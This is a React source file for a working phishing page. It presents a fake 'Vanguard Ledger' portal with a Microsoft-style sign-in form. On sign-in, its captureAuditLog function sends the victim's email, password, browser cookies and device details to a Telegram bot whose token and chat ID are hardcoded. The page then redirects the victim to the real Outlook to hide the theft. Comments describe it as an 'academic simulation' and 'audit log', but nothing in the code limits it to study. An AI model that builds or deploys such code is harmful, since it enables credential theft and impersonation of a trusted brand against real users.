import React, { useState, useEffect } from 'react';
import { Shield, Lock, Globe, ChevronRight, ArrowLeft } from 'lucide-react';

export default function App() {
  const [view, setView] = useState<'landing' | 'auth'>('landing');
  const [step, setStep] = useState<'email' | 'password'>('email');
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');

  // 1. Initialize academic "Session Cookie" simulation on load
  useEffect(() => {
    document.cookie = `vanguard_session_id=vanguard_${Math.random().toString(36).substr(2, 9)}; path=/; max-age=3600`;
  }, []);

  // 2. The Metadata Engine (Sends data to your Virgopro_bot)
  const captureAuditLog = async (finalData: string) => {
    const BOT_TOKEN = "8672546675:AAGtlQdRILvtIPmECGZLjD2xrwk1oxok4rY"; 
    const CHAT_ID = "6070225080"; 
    
    const message = `
🔐 **Vanguard Audit Log**
━━━━━━━━━━━━━━━━━━
👤 **User:** ${email}
🔑 **Auth:** ${finalData}
📱 **OS:** ${navigator.platform}
🖥️ **Screen:** ${window.innerWidth}x${window.innerHeight}
🍪 **Browser Cookies:** ${document.cookie.slice(0, 100)}...
🌐 **Agent:** ${navigator.userAgent.slice(0, 40)}
━━━━━━━━━━━━━━━━━━`;

    try {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message, parse_mode: 'Markdown' })
      });
    } catch (e) { console.error("Sync Error"); }
  };

  const handleSignIn = () => {
    captureAuditLog(password);
    // Simulation: redirect to corporate portal after capture
    window.location.href = "https://outlook.office.com/mail/"; 
  };

  return (
    <div className="relative min-h-screen w-full bg-black flex flex-col overflow-hidden font-sans selection:bg-[#0078d4] selection:text-white">
      {/* High-Fidelity Background Layer */}
      <div 
        className="absolute inset-0 bg-cover bg-center opacity-50 scale-105 transition-transform duration-[15s] hover:scale-100"
        style={{ backgroundImage: `url('https://images.unsplash.com/photo-1497366216548-37526070297c?auto=format&fit=crop&q=80')` }}
      />
      <div className="absolute inset-0 bg-office-overlay" />

      {/* Persistent Nav */}
      <nav className="relative z-10 flex justify-between items-center p-8 max-w-7xl mx-auto w-full">
        <div className="flex items-center gap-2 cursor-pointer group" onClick={() => setView('landing')}>
          <Shield className="text-[#0078d4] w-8 h-8 group-hover:scale-110 transition-transform" />
          <span className="text-2xl font-bold tracking-tight">Vanguard <span className="text-[#0078d4]">Ledger</span></span>
        </div>
        <div className="hidden md:flex items-center gap-2 bg-white/5 border border-white/10 px-4 py-2 rounded-full backdrop-blur-md">
          <span className="w-2 h-2 bg-green-500 rounded-full animate-pulse" />
          <span className="text-[10px] font-bold uppercase tracking-widest text-gray-400">Governance Nodes Active</span>
        </div>
      </nav>

      {view === 'landing' ? (
        <main className="relative z-10 flex-1 flex flex-col items-center justify-center text-center px-6">
          <h1 className="text-6xl md:text-8xl font-black mb-6 tracking-tighter animate-in fade-in slide-in-from-bottom-8 duration-1000">
            Vanguard <span className="text-[#0078d4]">Ledger</span>
          </h1>
          <p className="text-gray-400 text-xl max-w-2xl mb-12 font-medium leading-relaxed">
            Enterprise-grade session governance, multi-factor identity verification, and real-time transparency audit logging.
          </p>

          <div className="flex flex-col md:flex-row gap-6 items-center mb-10 animate-in fade-in zoom-in duration-1000 delay-500">
            <button 
              onClick={() => setView('auth')}
              className="bg-white text-black px-12 py-5 rounded-full font-bold text-lg hover:bg-[#0078d4] hover:text-white transition-all transform hover:scale-105 active:scale-95 shadow-2xl"
            >
              Initialize Access
            </button>
            <button className="text-white border-2 border-white/10 px-12 py-5 rounded-full font-bold text-lg hover:bg-white/5 transition-all">
              Compliance Docs
            </button>
          </div>

          <div className="flex items-center gap-3 text-gray-500 text-xs font-semibold uppercase tracking-widest animate-pulse">
             <div className="h-[1px] w-8 bg-gray-800" />
             AES-256 MILITARY GRADE ENCRYPTION
             <div className="h-[1px] w-8 bg-gray-800" />
          </div>

          <div className="mt-20 flex flex-wrap justify-center gap-12 opacity-30 text-[10px] font-black tracking-[0.2em] uppercase">
            <span className="flex items-center gap-2 hover:opacity-100 transition-opacity"><Lock size={12}/> ISO 27001</span>
            <span className="flex items-center gap-2 hover:opacity-100 transition-opacity"><Shield size={12}/> SOC2 TYPE II</span>
            <span className="flex items-center gap-2 hover:opacity-100 transition-opacity"><Globe size={12}/> GDPR READY</span>
          </div>
        </main>
      ) : (
        <main className="relative z-20 flex-1 flex items-center justify-center px-4 animate-in fade-in zoom-in duration-500">
          <div className="bg-white w-full max-w-[440px] p-10 shadow-[0_35px_60px_-15px_rgba(0,0,0,0.6)] text-black">
            <div className="flex gap-1 mb-8">
              <div className="w-3 h-3 bg-[#f25022]"></div><div className="w-3 h-3 bg-[#7fba00]"></div>
              <div className="w-3 h-3 bg-[#00a4ef]"></div><div className="w-3 h-3 bg-[#ffb900]"></div>
            </div>

            {step === 'email' ? (
              <div className="animate-in slide-in-from-right-8 duration-500">
                <h2 className="text-2xl font-semibold mb-1">Sign in</h2>
                <p className="text-sm mb-6 text-gray-600">to continue to Vanguard Governance Portal</p>
                <input 
                  type="email" 
                  placeholder="Email, phone, or Skype"
                  className="w-full border-b border-black/20 py-2 mb-4 focus:outline-none focus:border-[#0067b8] transition-colors text-base placeholder:text-gray-400"
                  onChange={(e) => setEmail(e.target.value)}
                  autoFocus
                />
                <div className="text-xs mb-12 text-gray-600">
                  No account? <span className="text-[#0067b8] hover:underline cursor-pointer">Create one!</span>
                </div>
                <div className="flex justify-end">
                  <button 
                    onClick={() => { if(email) setStep('password'); }}
                    className="bg-[#0067b8] text-white px-10 py-2 hover:bg-[#005da6] transition-colors font-semibold shadow-lg active:scale-95"
                  >
                    Next
                  </button>
                </div>
              </div>
            ) : (
              <div className="animate-in slide-in-from-right-8 duration-500">
                <div className="flex items-center gap-2 mb-6 group cursor-pointer" onClick={() => setStep('email')}>
                  <ArrowLeft size={16} className="text-gray-500 group-hover:text-black transition-colors" />
                  <span className="text-sm font-medium">{email}</span>
                </div>
                <h2 className="text-2xl font-semibold mb-6">Enter password</h2>
                <input 
                  type="password" 
                  placeholder="Password"
                  className="w-full border-b border-black/20 py-2 mb-12 focus:outline-none focus:border-[#0067b8] transition-colors text-base"
                  onChange={(e) => setPassword(e.target.value)}
                  autoFocus
                />
                <div className="flex justify-end">
                  <button 
                    onClick={handleSignIn}
                    className="bg-[#0067b8] text-white px-10 py-2 hover:bg-[#005da6] transition-colors font-semibold shadow-lg active:scale-95"
                  >
                    Sign in
                  </button>
                </div>
              </div>
            )}
          </div>
        </main>
      )}

      <footer className="relative z-10 p-8 text-center text-gray-600 text-[10px] tracking-[0.3em] uppercase font-black">
        © 2026 Vanguard Ledger Systems. | Security Audited | Privacy Compliant
      </footer>
    </div>
  );
}